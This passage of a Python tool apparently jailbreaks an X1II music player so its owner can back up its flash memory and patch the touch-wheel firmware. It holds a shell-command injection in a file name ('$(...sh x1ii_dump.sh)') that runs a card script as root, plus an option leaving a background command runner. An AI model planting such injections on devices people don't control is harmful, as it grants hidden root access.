         oob=False, oob_bin=None, full=False, mcu_sens=False, low=None, mid=None, high=None,
         target='low', mcusoft_bin=None):
    check_name(TRIGGER)
    if sum(1 for x in (backup, oob, full, mcu_sens) if x) > 1:
        sys.exit('choose only one of --backup / --oob / --full / --mcu-sens')
    d = os.path.join(card, subdir) if subdir else card
    os.makedirs(d, exist_ok=True)
    print('creating trigger files in', d,
          '(--full)' if full else '(--backup)' if backup else '(--oob)' if oob else '(--mcu-sens)' if mcu_sens else '(--info-only)' if info_only else '')
    # .cue (first 4 bytes must be FF FE xx xx) + same-base-name audio file
    write(os.path.join(d, TRIGGER + '.cue'), b'\xff\xfe' + 'REM X1II dump trigger\n'.encode('utf-16-le'))
    write(os.path.join(d, TRIGGER + '.flac'), minimal_flac())
    if lrc:
        # alternative trigger: LoadLyric() runs when the track is played (lyric display on)
        t = 'b$(cd $HOME;cd mnt;cd mmc;sh x1ii_dump.sh)'
        write(os.path.join(d, t + '.lrc'), b'\xff\xfe' + '[00:00.00]x1ii dump\n'.encode('utf-16-le'))
        write(os.path.join(d, t + '.mp3'), b'')
    if mcu_sens:
        sys.path.insert(0, _HERE)
        import step84_mcu_sens_patch as sp
        src_bin = mcusoft_bin or os.path.normpath(os.path.join(_HERE, '..', 'work', 'mcu', 'mcusoft.bin'))
        base = bytearray(open(src_bin, 'rb').read())
        if len(base) != 0x249A:
            sys.exit('unexpected mcusoft.bin size: %d' % len(base))
        for lvl, p in sp.PRESETS.items():
            if struct.unpack_from('<H', base, p['thr_at'] - sp.BASE)[0] != p['thr']:
                sys.exit('mcusoft.bin does not look like the known X1II MCU image (thr @0x%x)' % p['thr_at'])
        data = bytearray(base)
        changed = []
        for opt, lvl in ((low, 1), (mid, 2), (high, 3)):
            if not opt:
                continue
            parts = str(opt).split(',')
            thr = int(parts[0], 0)
            cnt = int(parts[1], 0) if len(parts) > 1 else None
            if not (0 < thr <= 0xFFFF):
                sys.exit('threshold out of range: %s' % opt)
            if thr > 0x400:
                print('  note: threshold %d is much larger than stock (130..270); touch may stop triggering' % thr)
            p = sp.PRESETS[lvl]
            struct.pack_into('<H', data, p['thr_at'] - sp.BASE, thr)
            changed.append('%s.threshold=%d' % (p['name'], thr))
            if cnt is not None:
                if p['cnt_at'] is None:
                    if cnt != 1:
                        print('  note: UI high block encodes count 1 in the opcode; count not patched')
                else:
                    if not (0 < cnt <= 255):
                        sys.exit('count out of range: %s' % opt)
                    for ca in p['cnt_at']:
                        data[ca - sp.BASE] = cnt
                    changed.append('%s.counts=%d' % (p['name'], cnt))
        target = (target or 'low').lower()
        pre_map = {'low': ('2', '低', '中'), 'mid': ('3', '中', '高'), 'high': ('1', '高', '低')}
        if target not in pre_map:
            sys.exit('--target must be low / mid / high')
        pre, tlabel, plabel = pre_map[target]
        script = MCUSENS_SCRIPT.replace('__PRE__', pre).replace('__TARGET_LABEL__', tlabel).replace('__PRE_LABEL__', plabel)
        write(os.path.join(card, 'x1ii_dump.sh'), script)
        out = os.path.join(card, 'x1ii_tools')
        os.makedirs(out, exist_ok=True)
        txt = sp.make_mcusoft_txt(bytes(data))
        dst = os.path.join(out, 'mcusoft.sens.txt')
        with open(dst, 'wb') as f:
            f.write(txt)
        print('  wrote %-60s %6d bytes' % ('x1ii_tools/mcusoft.sens.txt', len(txt)))
        import hashlib
        info = ['X1II MCU touch-wheel sensitivity patch', 'target=%s pre_toggle=%s' % (target, pre),
                ('changes: ' + ', '.join(changed)) if changed else 'changes: (none - original presets)',
                'orig mcusoft.bin md5: ' + hashlib.md5(bytes(base)).hexdigest(),
                'patched mcusoft.bin md5: ' + hashlib.md5(bytes(data)).hexdigest(),
                'patched mcusoft.txt md5: ' + hashlib.md5(txt).hexdigest(), '']
        info_path = os.path.join(out, 'mcusoft.sens.info.txt')
        with open(info_path, 'w', encoding='utf-8', newline='\n') as f:
            f.write('\n'.join(info))
        print('  wrote %-60s %6d bytes' % ('x1ii_tools/mcusoft.sens.info.txt', os.path.getsize(info_path)))
        print()
        print('MCU SENSITIVITY PATCH card ready:')
        print('  target UI level: %s (pre-toggle SENSITIVITY=%s, shows %s in the menu)' % (tlabel, pre, plabel))
        print('  put the card in the X1II, open the trigger folder in the file browser (UI freezes <2 s):')
        print('    -> x1ii_mcusens/DONE appears on the card (backup/ has the original files;')
        print('       verify.txt + log.txt show md5 / MCUUPDATE / SENSITIVITY)')
        print('  then REBOOT the player: it shows "正在更新程序" progress -> "程序更新成功" ->')
        print('    auto reboot (~15-30 s).  Then go to System Settings -> 转盘灵敏度 and press')
        print('    ONCE: it switches %s -> %s and sends the new preset to the MCU.' % (plabel, tlabel))
        print('  (If update fails: screen shows "程序更新失败"; the device still boots - put the')
        print('   card back in, delete x1ii_mcusens/DONE, trigger again to retry.)')
        if subdir:
            print('NOTE: trigger pair is in %s/ but x1ii_dump.sh + x1ii_tools/ are at the card root.' % subdir)
        return
    if full:
        write(os.path.join(card, 'x1ii_dump.sh'), FULL_SCRIPT)
        src = oob_bin or DEFAULT_OOB_BIN
        if not os.path.isfile(src):
            sys.exit('oobread binary not found: %s (build it with tools/step76_build_oobread.py)' % src)
        out = os.path.join(card, 'x1ii_tools')
        os.makedirs(out, exist_ok=True)
        dst = os.path.join(out, 'oobread')
        shutil.copyfile(src, dst)
        print('  copied oobread %d bytes -> x1ii_tools/oobread' % os.path.getsize(dst))
        print()
        print('ONE-SHOT FULL BACKUP card ready:')
        print('  put the card in the X1II and enter the trigger folder in the file browser')
        print('  (or run "Update Media lib"). ONE trigger writes x1ii_full/ on the card:')
        print('    mtdN.data.img (dd) + oob/mtdN.oob.img (64 OOB bytes/page) +')
        print('    oob/mtdN.badblocks.bin + rootfs.tar + conf.tar + etc_live.tar + tmp.tar')
        print('    + flat config/MCU files + system snapshot + md5sum.txt + DONE')
        print('  ~220 MB, UI freezes ~10-12 min - do not power off until x1ii_full/DONE')
        print('  (DONE guard: re-triggering later is a no-op; delete x1ii_full/ for a fresh run).')
        print('  Copy x1ii_full/ to the PC, then:')
        print('    python tools/x1ii_oob_merge.py <x1ii_full dir>    -> mtdN.full.oob.img')
        print('    python tools/x1ii_backup_verify.py <x1ii_full dir>')
        if subdir:
            print('NOTE: trigger pair is in %s/ but x1ii_dump.sh + x1ii_tools/ are at the card root.' % subdir)
        return
    if oob:
        write(os.path.join(card, 'x1ii_dump.sh'), OOB_SCRIPT)
        src = oob_bin or DEFAULT_OOB_BIN
        if not os.path.isfile(src):
            sys.exit('oobread binary not found: %s (build it with tools/step76_build_oobread.py)' % src)
        out = os.path.join(card, 'x1ii_tools')
        os.makedirs(out, exist_ok=True)
        dst = os.path.join(out, 'oobread')
        shutil.copyfile(src, dst)
        print('  copied oobread %d bytes -> x1ii_tools/oobread' % os.path.getsize(dst))
        print()
        print('OOB-ONLY DUMP card ready (completes x1ii_full/oob/ if x1ii_full exists on the card,')
        print('                  else writes x1ii_backup/oob/ next to a --backup data dump):')
        print('  put the card in the X1II and enter the trigger folder in the file browser')
        print('  (or run "Update Media lib"). The device writes x1ii_full/oob/ (or x1ii_backup/oob/):')
        print('    mtd0..5.oob.img (64 raw OOB bytes per page: 65536 / 131072 / 131072 /')
        print('    2949120 / 589824 / 262144 bytes) + mtdN.badblocks.bin (u64 LE offsets).')
        print('  ~4 MB total, UI freezes ~3-4 min. Copy oob/ back to the PC next to mtdN.data.img:')
        print('    python tools/x1ii_oob_merge.py <x1ii_full or x1ii_backup dir>')
        print('  which builds mtdN.full.oob.img = data.img + oob.img (2048+64 bytes per page).')
        return
    if backup:
        script = BACKUP_SCRIPT
        write(os.path.join(card, 'x1ii_dump.sh'), script)
        td = tools_dir or DEFAULT_TOOLS_DIR
        out = os.path.join(card, 'x1ii_tools')
        if not os.path.isdir(td):
            sys.exit('tools dir not found: %s' % td)
        os.makedirs(out, exist_ok=True)
        print('copying mtd-utils (Debian mipsel 20080508) to x1ii_tools/:')
        for name in BACKUP_TOOLS:
            src = os.path.join(td, name)
            if not os.path.isfile(src):
                sys.exit('missing tool: %s' % src)
            dst = os.path.join(out, name)
            shutil.copyfile(src, dst)
            print('  copied %-14s %7d bytes -> x1ii_tools/' % (name, os.path.getsize(dst)))
        print()
        print('FULL BACKUP card ready:')
        print('  put the card in the X1II and enter the trigger folder in the file browser')
        print('  (or run "Update Media lib"). The device writes x1ii_backup/ on the card:')
        print('    ~460 MB, UI freezes ~3-6 min while the script runs - do not power off.')
        print('  When x1ii_backup/DONE appears, the dump is complete; copy the folder off')
        print('  the card. Re-triggering afterwards is a no-op (DONE guard).')
        print('  For a fresh copy later, delete x1ii_backup/ on the card first.')
        if subdir:
            print('NOTE: trigger pair is in %s/ but x1ii_dump.sh + x1ii_tools/ are at the card root.' % subdir)
        return
    script = DUMP_SCRIPT.replace('__MTD_LIST__', ' '.join(str(i) for i in mtds))
    parts = DUMP_PARTS.replace('__MTD_LIST__', ' '.join(str(i) for i in mtds))
    script = script.replace('__DUMP_PARTS__', INFO_ONLY if info_only else parts)
    script = script.replace('__WATCH__', WATCH if watch else '')
    write(os.path.join(card, 'x1ii_dump.sh'), script)
    print()
    print('on the device: insert card, then either open the file browser and enter the folder')
    print('               %s' % (subdir or '(card root)'))
    print('               or run "Update Media lib".  The UI freezes for the duration of the dump.')
    print('               Afterwards the card holds x1ii_dump/ with mtd*.img + logs.')
    if subdir:
        print('NOTE: with --subdir the trigger script must still be at the card root (x1ii_dump.sh) - ok.')


def show():
    print('trigger file   :', TRIGGER + '.cue', '(+ same name .flac)')
    print('device runs    : iconv -f unicodelittle -t utf-8 "/mnt/mmc/%s.cue" > /tmp/tmploadcue.txt' % TRIGGER)
    print('sh executes    : cd $HOME;cd mnt;cd mmc;sh x1ii_dump.sh   (as root, cwd = card root)')
    print('then iconv fails harmlessly and /tmp/tmploadcue.txt is created empty')


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest='cmd', required=True)
    p = sub.add_parser('make'); p.add_argument('card')
    p.add_argument('--backup', action='store_true',
                   help='FULL archival backup: complete backup script (NAND data+OOB via nanddump, '
                        'data-only dd, tars, md5) + copy Debian mipsel mtd-utils to x1ii_tools/')
    p.add_argument('--tools-dir', default=None,
                   help='directory holding the mipsel nanddump/nandwrite/... (default: %s)' % DEFAULT_TOOLS_DIR)
    p.add_argument('--oob', action='store_true',
                   help='OOB-only dump: writes <card>/x1ii_full/oob/ (if x1ii_full/mtd0.data.img exists) '
                        'or x1ii_backup/oob/ using x1ii_tools/oobread (static MIPS ELF, Ingenic MTD ABI); '
                        'companion to data.img (merge with x1ii_oob_merge.py)')
    p.add_argument('--full', action='store_true',
                   help='ONE-SHOT full backup: data (dd) + OOB (oobread) + badblocks + tars + '
                        'snapshot + md5 in one trigger, into x1ii_full/')
    p.add_argument('--mcu-sens', action='store_true',
                   help='install a patched MCU firmware text (touch-wheel sensitivity presets) + set '
                        'Config.ini MCUUPDATE=1; next boot the app BSL-flashes the MSP430')
    p.add_argument('--low', help='patch UI low preset: THRESHOLD[,COUNT] (e.g. 0x180,8)')
    p.add_argument('--mid', help='patch UI mid preset: THRESHOLD[,COUNT]')
    p.add_argument('--high', help='patch UI high preset: THRESHOLD (count stays 1)')
    p.add_argument('--target', default='low', choices=['low', 'mid', 'high'],
                   help='UI level to apply after the update (sets pre-toggle SENSITIVITY)')
    p.add_argument('--oob-bin', default=None,
                   help='path to the oobread binary (default: %s)' % DEFAULT_OOB_BIN)
    p.add_argument('--all', action='store_true', help='(light mode) also dump mtd3 (the 90 MiB rootfs)')
    p.add_argument('--watch', action='store_true', help='leave a background runner that executes cmd.sh from the card')
    p.add_argument('--lrc', action='store_true', help='add the alternative .lrc/.mp3 (play) trigger')
    p.add_argument('--subdir', help='put the trigger pair in this sub-folder of the card')
    p.add_argument('--info-only', action='store_true', help='harmless first test: only collect /proc, dmesg, ps, env (no dumps)')
    sub.add_parser('show')
    a = ap.parse_args()
    if a.cmd == 'show':
        show()
    else:
        mtds = [0, 1, 2, 4, 5] + ([3] if a.all else [])
        make(a.card, mtds, a.watch, a.lrc, a.subdir, a.info_only, a.backup, a.tools_dir,
             a.oob, a.oob_bin, a.full, a.mcu_sens, a.low, a.mid, a.high, a.target)


if __name__ == '__main__':
    main()
